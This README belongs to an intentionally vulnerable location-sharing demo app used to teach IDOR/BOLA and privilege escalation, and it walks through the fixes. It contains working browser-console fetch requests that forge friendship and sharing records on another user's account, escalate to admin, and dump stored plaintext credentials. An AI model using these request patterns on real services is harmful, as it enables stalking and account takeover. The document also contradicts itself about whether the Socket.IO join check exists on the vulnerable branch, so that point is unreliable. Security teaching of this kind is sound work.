# GeoTrace &mdash; IDOR/BOLA & privilege escalation demo

- **`main`** &mdash; vulnerable build, for showing the attacks
- **`fixed`** &mdash; same app, with ownership checks added, for showing the fix

## Setup

```
npm install
cp .env.example .env   # then paste your Neon/Supabase DATABASE_URL into .env
npm run seed
npm run dev
```

The startup log says which database is in use
(`using postgres database` or `using json-file database`). Skip the `.env`
step to use the JSON file.

### Database

| table             | what a row means |
|-------------------|------------------|
| `users`           | one account: `id SERIAL`, username, password, display name, role, last lat/lng, `location_on` |
| `friendships`     | `(owner_id, friend_id)`: friend_id is on owner_id's friend list |
| `location_shares` | `(owner_id, viewer_id)`: owner_id shares live location with viewer_id |


- User ids are `SERIAL` (1, 2, 3, &hellip;) on purpose so the IDOR is easy to
  show. Random UUIDs would make ids harder to guess but would **not** fix the
  bug. Guessing an id is the easy part; the server still has to check
  ownership. The fix on `fixed` is the ownership check, not the id format.
- `server/db.js` does no authorization at all. It is the same file on both
  branches. All the vulnerable and fixed logic lives in `server/index.js`.

Demo accounts (seeded by `npm run seed`):

| username | password | role  | note |
|----------|----------|-------|------|
| alice    | alicepw  | user  | victim |
| bob      | bobpw    | user  | attacker |
| carol    | carolpw  | user  | bystander |
| root     | rootpw   | admin | the role Bob will escalate into |

## How the app is supposed to work

- Log in with your regular account
- Search for friends and add them (people who are already your friends show a disabled "Friends" button instead of "Add friend")
- Remove a friend from your profile page. Removing someone also stops sharing your location with them, so adding them back later doesn't silently turn sharing back on
- Your profile lists your friends and lets you toggle, per-friend, whether you share your live location with them. A "Start sharing" button uses `navigator.geolocation.watchPosition` and streams your coordinates over a Socket.IO room named `location-<yourId>`
- Viewing a friend's page offers a "View live location" button, which (if that friend has shared with you) fetches their last known position and joins their Socket.IO room for live updates on a Leaflet map.

Every one of those actions is implemented as a normal REST call that takes
the acting user's id from the **URL path or request body**, e.g.
`POST /api/users/:id/friends`, `DELETE /api/users/:id/friends/:friendId`,
`POST /api/users/:id/share`. On `main`, those routes check that *someone* is logged in, but never check that the
id in the URL matches the id of the session making the call. That's the
bug, and it's the same shape as most real-world BOLA findings: a
correctly-written feature, with one missing comparison.

Importantly, the *read* side (`GET /api/users/:id/location`, and the
Socket.IO `join-location` handler) is **not** the vulnerability on either
branch &mdash; both correctly enforce the real business rule (you must be
the owner, or be both a friend of theirs and in their `sharingWith` list)
even on `main`. A true stranger who never touches Alice's account at all
is refused, and so is Bob if he's only done one of the two steps below.
The vulnerability is narrowly that the two *write* endpoints
(`/friends`, `/share`) let an attacker forge both halves of that rule
using someone else's id, so the honest-looking check on the read side ends
up being satisfied by forged data instead of a real friendship and a real
consent click.

Other notes:
- Passwords are stored and compared in plaintext on purpose, to keep the
  demo minimal &mdash; call this out separately from the IDOR/BOLA findings,
  it's a different vulnerability class (improper credential storage) and a
  real fix would hash with bcrypt/argon2.
- Session cookies are the unsigned default from `express-session` with a
  hardcoded secret; fine for a local demo, not for anything deployed.
  
# Horizontal attack
On a regular window, login as Alice. On an incognito, log in as Bob.

Paste in Bob's console:
```
fetch('/api/users/1/location', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```
Expect: `{error: "This user has not shared their location with you"}`

Still in Bob's console: (notice the `1` in the URL is Alkice's ID, not Bob's)
```
fetch('/api/users/1/friends', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'same-origin',
  body: JSON.stringify({ friendId: 2 })
}).then(r => r.json()).then(console.log)
```
Expect: Alice’s full record back, now showing `"friends":[2]`

Check that it's still not enough on its own:
```
fetch('/api/users/1/location', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```
Expect: still the "not shared" error

Force the share-toggle:
```
fetch('/api/users/1/share', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'same-origin',
  body: JSON.stringify({ friendId: 2, share: true })
}).then(r => r.json()).then(console.log)
```
Expect: Alice’s record now showing `"sharingWith":[2]`

Read Alice's location:
```
fetch('/api/users/1/location', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```
Expect: `{lat: ..., lng: ..., locationOn: false}`

# Vertical attack

Change Bob's role to admin
```
fetch('/api/users/2', {
  method: 'PATCH',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'same-origin',
  body: JSON.stringify({ role: 'admin' })
}).then(r => r.json()).then(console.log)
```

Verify he can see everyone's credentials:
```
fetch('/api/admin/users?admin=true', { credentials: 'same-origin' })
  .then(r => r.json()).then(console.log)
  ```

# Fixes
The REAL fix is this function:
```
function requireSelf(req, res, next) {
  if (Number(req.params.id) !== req.session.userId) {
    return res.status(403).json({ error: 'You can only do this for your own account' });
  }
  next();
}
```
The issue with the vulnerable build is that every route trusts `req.params.id / req.body.friendId` as the identity instead of checking it against `req.session.userId` to see who it actually is.

## Route by Route
### `GET /api/users/:id`  
No `requireSelf` middleware (you need to look at other people's public profiles), but it manually branches: 

`if (Number(req.params.id) === req.session.userId) return res.json(u);`

Returns the full private record only to the owner. Everyone else gets `publicUser(u)` (id/username/displayName only, no friends/sharingWith/role/coords). This kills the BOLA where any logged-in user could pull anyone's full record.

### `GET /api/users/:id/location`
Adds `canViewLocation(owner, viewerId)`, which requires both `owner.friends.includes(viewerId)` and `owner.sharingWith.includes(viewerId)`. Checking `sharingWith` alone wouldn't be enough since the two lists aren't referentially linked.

### `POST /api/users/:id/friends`
Now has `requireSelf` in its chain, so you can only push an entry onto your own friends list. This closes the "add myself to the victim's friends list" BOLA.

### `DELETE /api/users/:id/friends/:friendId`
Also gets `requireSelf`. On `main`, Bob could call `DELETE /api/users/1/friends/3` and silently remove Carol from Alice's friend list (and stop Alice sharing with her).

### `POST /api/users/:id/share`
Also gets `requireSelf`, and a new check `if (!owner.friends.includes(Number(friendId))) return res.status(400)`, so even the owner can't share with someone who isn't already a friend — closes the "force Alice to share with Bob" exploit.

### `GET /api/admin/users`
Swaps the client-controlled `req.query.admin !== 'true'` check for `requireRole('admin')`, which looks up the session's actual stored role server-side via db.`getUserById(req.session.userId)`.

### Socket.IO `join-location`
Adds the session lookup (`io.engine.use(sessionMiddleware) + socket.request.session`) and the same `canViewLocation` check before `socket.join(...)`. In the vulnerable build this check doesn't exist at all on the join handler, so the fix is adding that check.
